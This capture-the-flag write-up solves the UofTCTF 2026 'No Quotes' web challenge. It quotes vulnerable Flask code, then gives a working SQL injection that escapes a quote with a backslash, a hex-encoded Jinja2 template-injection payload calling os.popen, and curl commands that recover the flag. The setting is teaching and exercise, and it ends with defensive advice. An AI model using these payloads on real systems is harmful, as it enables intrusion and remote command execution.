# No Quotes - UofTCTF 2026 Writeup

**Category:** Web
**Points:** 338
**Solves:** 8
**Author:** SteakEnthusiast

## TL;DR

SQL injection with a quote filter bypass using backslash escaping, chained with Server-Side Template Injection (SSTI) to get RCE and read the flag.

## Challenge Description

> Unless it's from "Go Go Squid!", no quotes are allowed here!

We're given source code for a Flask web application with a login page. The hint about "no quotes" tells us there's probably some injection going on, but quotes are filtered.

## Initial Analysis

Looking at the source code, we have a few interesting files:

### The Login Function (`app.py`)

```python
def waf(value: str) -> bool:
    blacklist = ["'", '"']
    return any(char in value for char in blacklist)

@app.post("/login")
def login():
    username = request.form.get("username", "")
    password = request.form.get("password", "")

    if waf(username) or waf(password):
        return render_template("login.html", error="No quotes allowed!", username=username)

    query = (
        "SELECT id, username FROM users "
        f"WHERE username = ('{username}') AND password = ('{password}')"
    )
    # ... executes query
```

Yikes! That's a classic SQL injection waiting to happen - the username and password are directly interpolated into the SQL query. But there's a WAF (Web Application Firewall) that blocks single and double quotes.

### The Home Page (Another Vuln!)

```python
@app.get("/home")
def home():
    if not session.get("user"):
        return redirect(url_for("index"))
    return render_template_string(open("templates/home.html").read() % session["user"])
```

Wait, what? They're using `render_template_string()` with user data? AND using Python's `%` string formatting? That's a Server-Side Template Injection (SSTI) vulnerability!

The template has `%s` which gets replaced with our username, and then Jinja2 processes the whole thing. If we can control what username gets stored in the session, we can inject template code.

### The Flag

```dockerfile
RUN echo "uoftctf{fake_flag}" > /root/flag.txt && \
    chmod 400 /root/flag.txt
# ...
RUN gcc /readflag.c -o /readflag
RUN chmod 4755 /readflag
```

The flag is only readable by root, but there's a SUID binary `/readflag` that we can execute to read it.

## The Attack Plan

1. **Bypass the quote filter** to perform SQL injection
2. **Use SQL injection** to log in with a malicious username (containing SSTI payload)
3. **SSTI triggers** when we visit `/home`, executing our code
4. **Run `/readflag`** to get the flag

## Step 1: SQL Injection Without Quotes

Here's where it gets clever. The SQL query looks like this:

```sql
SELECT id, username FROM users WHERE username = ('{username}') AND password = ('{password}')
```

In MySQL (and most SQL databases), the backslash `\` is an escape character. If we put a backslash right before the closing quote, it escapes that quote!

**If username = `\`**, the query becomes:

```sql
SELECT id, username FROM users WHERE username = ('\') AND password = ('...')
```

See what happened? The `'` after the backslash is now escaped, so it's treated as a literal character, not a string terminator. The string doesn't end until the NEXT quote - which is the one before our password!

So now `'\') AND password = ('` is the username string (which won't match anything), and everything after that in the password field is raw SQL we control.

## Step 2: Injecting Our Payload

Now we can use `UNION SELECT` to return whatever we want:

```
password = ) UNION SELECT 1,<our_payload>-- -
```

The full query becomes:

```sql
SELECT id, username FROM users
WHERE username = ('\') AND password = (') UNION SELECT 1,<payload>-- -')
```

The first part returns nothing (no user has that weird username), but our UNION gives us `id=1` and `username=<payload>`.

**But wait** - our payload needs to be a string, and we can't use quotes!

MySQL to the rescue: we can use hex encoding! `0x41424344` in MySQL is the same as `'ABCD'`. No quotes needed.

## Step 3: The SSTI Payload

For Jinja2 SSTI, a classic payload to get command execution is:

```
{{cycler.__init__.__globals__.os.popen('/readflag').read()}}
```

This walks through Python's object hierarchy to get to the `os` module, then runs `popen()` to execute our command.

Let's convert it to hex:

```python
payload = "{{cycler.__init__.__globals__.os.popen('/readflag').read()}}"
hex_payload = "0x" + payload.encode().hex()
# Result: 0x7b7b6379636c65722e5f5f696e69745f5f2e5f5f676c6f62616c735f5f2e6f732e706f70656e28272f72656164666c616727292e7265616428297d7d
```

## Step 4: Putting It All Together

**Final exploit:**

- **Username:** `\`
- **Password:** `) UNION SELECT 1,0x7b7b6379636c65722e5f5f696e69745f5f2e5f5f676c6f62616c735f5f2e6f732e706f70656e28272f72656164666c616727292e7265616428297d7d-- -`

```bash
# Login with the payload
curl -s -c cookies.txt -X POST \
  "https://no-quotes-b32e2b6dead8897c.chals.uoftctf.org/login" \
  -d "username=\\&password=) UNION SELECT 1,0x7b7b6379636c65722e5f5f696e69745f5f2e5f5f676c6f62616c735f5f2e6f732e706f70656e28272f72656164666c616727292e7265616428297d7d-- -"

# Visit home page to trigger SSTI
curl -s -b cookies.txt "https://no-quotes-b32e2b6dead8897c.chals.uoftctf.org/home"
```

And in the response:

```html
<p class="subtitle">Welcome, <span class="mono">uoftctf{w0w_y0u_5UcC355FU1Ly_Esc4p3d_7h3_57R1nG!}
</span></p>
```

## Flag

```
uoftctf{w0w_y0u_5UcC355FU1Ly_Esc4p3d_7h3_57R1nG!}
```

## Key Takeaways

1. **Blacklist filters are weak** - blocking quotes doesn't stop SQL injection when you can use escape characters or encoding
2. **Chained vulnerabilities** - SQLi alone wouldn't give us the flag, but combined with SSTI we get RCE
3. **Never use string formatting with `render_template_string()`** - always pass variables safely through the context parameter
4. **Parameterized queries exist for a reason** - use them!

Fun challenge that required combining multiple web vulnerabilities. The "Go Go Squid!" reference in the description was a nice touch (it's a Chinese drama where one of the main characters is named Wu Bai, and "no quotes" = "no bai" sounds similar... okay maybe that's a stretch).
